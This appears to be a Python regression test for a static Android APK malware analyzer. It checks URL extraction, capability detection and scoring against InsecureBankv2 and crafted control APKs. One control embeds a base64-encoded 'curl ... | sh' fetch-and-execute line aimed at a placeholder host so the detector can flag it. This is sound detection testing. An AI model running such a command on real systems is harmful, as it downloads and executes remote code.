"""Offline regression matrix against independently sourced APKs and adversarial controls."""

import base64
import json
import zipfile
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit

from services.analysis.process import json_tool
from services.worker.tasks import compute

ROOT = Path(__file__).resolve().parents[1]
DATA = ROOT / "var/apk-validation"
results = []


def run(path):
    import sys

    return json_tool([sys.executable, "-m", "services.analysis.android", str(path)], ROOT)


def normalize(url):
    p = urlsplit(url)
    return urlunsplit((p.scheme.lower(), p.netloc.lower(), p.path, p.query, ""))


def record(name, passed, **details):
    results.append({"case": name, "passed": passed, **details})
    print(name, "PASS" if passed else "FAIL", flush=True)


def derived(name, replacements):
    path = DATA / "controls" / name
    with zipfile.ZipFile(DATA / "controls/hello-world.apk") as source:
        with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
            for member in source.infolist():
                if member.filename not in replacements:
                    archive.writestr(member.filename, source.read(member))
            for member, data in replacements.items():
                archive.writestr(member, data)
    path.chmod(0o600)
    return path


if __name__ == "__main__":
    original = run(DATA / "InsecureBankv2.apk")
    (DATA / "android-new.json").write_text(json.dumps(original, indent=2))
    actual = {i["value"] for i in original["indicators"] if i["type"] == "url"}
    known = {
        normalize(u)
        for u in json.loads((DATA / "dex-string-table-comparison.json").read_text())["unique_urls"]
    }
    record(
        "independent DEX baseline",
        known <= actual,
        expected=len(known),
        found=len(known & actual),
        missing=sorted(known - actual),
    )
    record(
        "original APK structural coverage",
        not original["coverage_warnings"] and original["manifest"]["package"] == "com.android.insecurebankv2",
        dex=original["dex_files"],
        counts=original["counts"],
    )
    record(
        "source-located capabilities",
        any(
            c["name"] == "SMS sending"
            and c["locations"][0]["method"].startswith("Lcom/android/insecurebankv2/")
            for c in original["capabilities"]
        ),
    )
    record(
        "identifier false positives removed",
        not any(
            i["value"]
            in {
                "androidmanifest.xml",
                "classes.dex",
                "resources.arsc",
                "widget.appcompat.button",
                "android.intent.action.search",
                "com.google.ads",
            }
            for i in original["indicators"]
        ),
    )
    for filename, package in [
        ("hello-world.apk", "de.rhab.helloworld"),
        ("TestActivity.apk", "tests.androguard"),
        ("com.politedroid_4.apk", "com.politedroid"),
    ]:
        r = run(DATA / "controls" / filename)
        record(
            filename,
            r["manifest"]["package"] == package and bool(r["dex_files"]) and not r["coverage_warnings"],
            security_findings=len(r["security_findings"]),
            url_count=sum(i["type"] == "url" for i in r["indicators"]),
        )
        if filename == "hello-world.apk":
            record(
                "ordinary hello-world negative control",
                r["security_score"] == 0 and not r["security_findings"] and not r["behavior_findings"],
            )
    with zipfile.ZipFile(DATA / "controls/hello-world.apk") as archive:
        second = archive.read("classes.dex")
    url = "https://encoded-control.invalid/beacon"
    encoded = base64.b64encode(base64.b64encode(url.encode("utf-16le")))
    path = derived(
        "multidex-and-assets.apk",
        {
            "classes2.dex": second,
            "assets/control.txt": b"https://plain-control.invalid/path\n"
            + encoded
            + b"\nhxxps://defanged-control[.]invalid/a",
            "assets/utf16.txt": "https://utf16-control.invalid/path".encode("utf-16le"),
        },
    )
    r = run(path)
    expected = {
        url,
        "https://plain-control.invalid/path",
        "https://defanged-control.invalid/a",
        "https://utf16-control.invalid/path",
    }
    found = {i["value"] for i in r["indicators"] if i["type"] == "url"}
    record(
        "multidex plus plain/UTF16/nested Base64/defanged assets",
        len(r["dex_files"]) == 2 and expected <= found,
        missing=sorted(expected - found),
    )
    encoded_row = next(i for i in r["indicators"] if i["value"] == url)
    record(
        "decoded indicator provenance",
        bool(encoded_row["context"]["locations"][0]["transformations"])
        and encoded_row["context"]["confirmed_c2"] is False,
    )
    embedded = run(
        derived(
            "embedded-script.apk",
            {"assets/control.txt": base64.b64encode(b"curl https://asset-control.invalid/payload | sh")},
        )
    )
    context = {"metadata": {"format": "APK"}, "android": embedded}
    context["heuristics"] = compute("heuristics", DATA / "controls/embedded-script.apk", context)
    record(
        "embedded script reaches independent malware scoring",
        compute("score", DATA, context)["score"] == 40
        and embedded["security_score"] == 0
        and any(
            f["id"] == "script.shell_pipeline" and f["origin"].startswith("assets/control.txt")
            for f in embedded["behavior_findings"]
        ),
    )
    broken = run(derived("malformed-dex.apk", {"classes.dex": b"dex\n035\0broken"}))
    record(
        "malformed DEX produces explicit gap", bool(broken["coverage_warnings"]) and not broken["dex_files"]
    )
    output = {
        "cases": results,
        "passed": all(r["passed"] for r in results),
        "scope": "Static APK regression tests; no APK execution, no external endpoint requests, no universal malware detection claim.",
    }
    (ROOT / "docs/android-validation.json").write_text(json.dumps(output, indent=2) + "\n")
    raise SystemExit(0 if output["passed"] else 1)
